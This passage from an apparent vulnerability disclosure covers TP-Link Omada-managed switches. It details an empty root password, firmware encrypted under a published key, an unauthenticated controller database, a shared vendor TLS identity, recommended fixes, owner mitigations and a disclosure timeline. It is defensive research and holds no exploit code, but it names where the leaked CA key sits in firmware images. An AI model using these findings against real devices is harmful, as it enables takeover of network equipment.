- **Pre-auth information leak.** An unauthenticated `POST /data/login.json` returns `{"data":{"mByCtrl":1,...}}`, which tells anyone on the network whether the switch is adopted by an Omada controller.
- **Management services on by default:** SSH, telnet, HTTP and HTTPS are all open. The SSH server announces `SSH-1.99-IPSSH-6.6.0`, so it still accepts SSH protocol 1. Telnet lands in the TP-Link CLI login.
- **Root has an empty password** in the initramfs `/etc/shadow`; the console getty is commented out in `/etc/inittab`, so serial only shows boot output. The initramfs also carries `/bin/diag` (the Realtek SDK diag shell), reachable only through the level-55 `rtk` CLI command.
- **Firmware encryption is a published constant.** Update files are whole-file DES-CBC without padding, under a key and IV that TP-Link ships in its own GPL source (`libservice.so.0.0.0`, symbol `des_key`, in `rtk-maple_gpl.tar.gz`). Public tools such as `robbins/tp-link-decrypt` decrypt them. The image is one "universal" build (`rtk-maple.all.bin`) for the SG2008, SG2016, SG2210MP, SG2210P, SG2218, SG2428, SL2428 and SG3xxx lines, with the model picked at runtime (the SG2210MP v1's profile is the generically named `OS_8G_150W`).
- **Firmware signing holds.** Every upgrade path (CLI, TFTP, web, ECS, auto-install) goes through `firmwareRsaSignVerify`: RSA-1024 with a hardcoded key over the MD5 of the file. No bypass was found, and forging one would need an MD5 second preimage. Details in [hardware-and-shell-routes.md](hardware-and-shell-routes.md), section 7, along with the other shell routes that were checked and ruled out (CLI `telnet`, certificate and SSH key import, config restore).
- **The Omada Software Controller's embedded MongoDB** (5.15.24.19) listens on 127.0.0.1:27217 without authentication. Anything running on the controller host can read the full device and statistics records, including each device's adoption credentials, which are stored encrypted with a controller-side key (not decrypted here).

## Recommended vendor fixes

**Why a shared vendor identity at all.** Pinning devices to `tp-link-CA` gives zero-configuration adoption: any genuine controller is trusted out of the box, and devices refuse non-TP-Link controllers. It adds no authentication, because the matching private key ships in every install. A per-install self-signed identity, pinned at adoption (trust on first use), would be strictly stronger. Its only cost is that first-use trust.

**The constraint.** A controller update alone can't fix issue 1. Devices trust anything under `tp-link-CA`, never check revocation, and ignore expiry (issue 3), so the extracted identity stays usable against every device that isn't updated. Every effective fix needs device firmware. The fixes below can be rolled out without breaking devices that are never updated:

1. **Bind `device verify` to the TLS session (the core fix).** Mix a TLS exporter value ([RFC 5705](https://www.rfc-editor.org/rfc/rfc5705)) into the `auth` hash. A relay has two different TLS sessions, so the relayed hash no longer verifies. This defeats the relay-and-inject chain even while the shared identity is still in use. ECSP already negotiates a protocol version (`_readParsePreConnectInfoRsp`), so updated pairs use the bound form and old pairs keep the current one.
2. **A per-install controller identity, served side by side with the old one.** The controller generates its own key on first start and sends the fingerprint to each device over the existing authenticated channel, and updated firmware pins it. Updated firmware marks itself in the ClientHello (a distinct SNI, or a new port), so the controller can present the per-install certificate to updated devices and the shared one to everything else.
3. **Fix the expiry handling, then reject the leaked identity.** Make `_ecs_verifySsl` stop accepting errors 9 and 10. Once controllers have moved to per-install identities, updated firmware should refuse the shared `CN=localhost` leaf outright.
4. **Put a credential on the Terminal shell.** Drop `-f root`, give root a password, and require the device admin credential (or a per-session secret derived from it) to open the shell. Then even a hijacked channel doesn't hand out root. Quote or validate `token` while you're there (issue 4).
5. **Say what can't be fixed.** Devices that never get updated keep trusting the shared identity. The advisory should say so and point owners at the mitigations below.

## Mitigations for an owner running this hardware

- Keep the switch's management interface on an isolated management VLAN; it trusts whatever host answers as its controller.
- Change the device account from its default before the switch is ever on a shared network, and treat that credential as the thing actually protecting the management channel — the TLS layer under it is a vendor-wide constant.
- Make the management network hard to get onto: ARP inspection or static ARP entries for the controller, so a LAN host can't place itself between controller and devices.
- Don't manage a site across the internet except inside a VPN. Remote (L3) adoption puts the whole route between controller and devices on the attack path.
- Treat the controller host as a device of the same criticality as the switches it manages — the terminal path turns controller access into root on every adopted switch.
- Replacing stock firmware with OpenWrt removes the entire path: there is no ECS, no rtty client, no empty root password, and none of the CLI or HTTPS issues. That is what was done here; see the [install guide](../README.md).

## Reproducing

See [`../poc/README.md`](../poc/README.md) for issues 1-2 and [`../poc/cli-debug-auth.py`](../poc/cli-debug-auth.py) for issue 6. For issue 7, `ca.key` and `ca.crt` are in `usrImage/data/` of any unpacked 1.0.9 image.

## Disclosure timeline

- 2026-12-14 to 2026-12-15: issues found on the author's own switch while porting OpenWrt to it.
- 2026-12-16: issues 1-4 reported to TP-Link's security contact (security@tp-link.com), with this write-up and the PoC. The first email bounced on the `.tar.xz` attachment; the resend with a `.zip` went through the same day.
- 2026-12-18: TP-Link replied, citing the products' end-of-life status, with no fix or CVE assignment offered. Models from the affected list (above) were still getting firmware in 2026: SG2428P v5 (5.20.27, June 2026) and SL2428P v6 (6.20.27 and 6.30.8, July 2026).
- Issues 5-7 were not part of that report and are first published here.
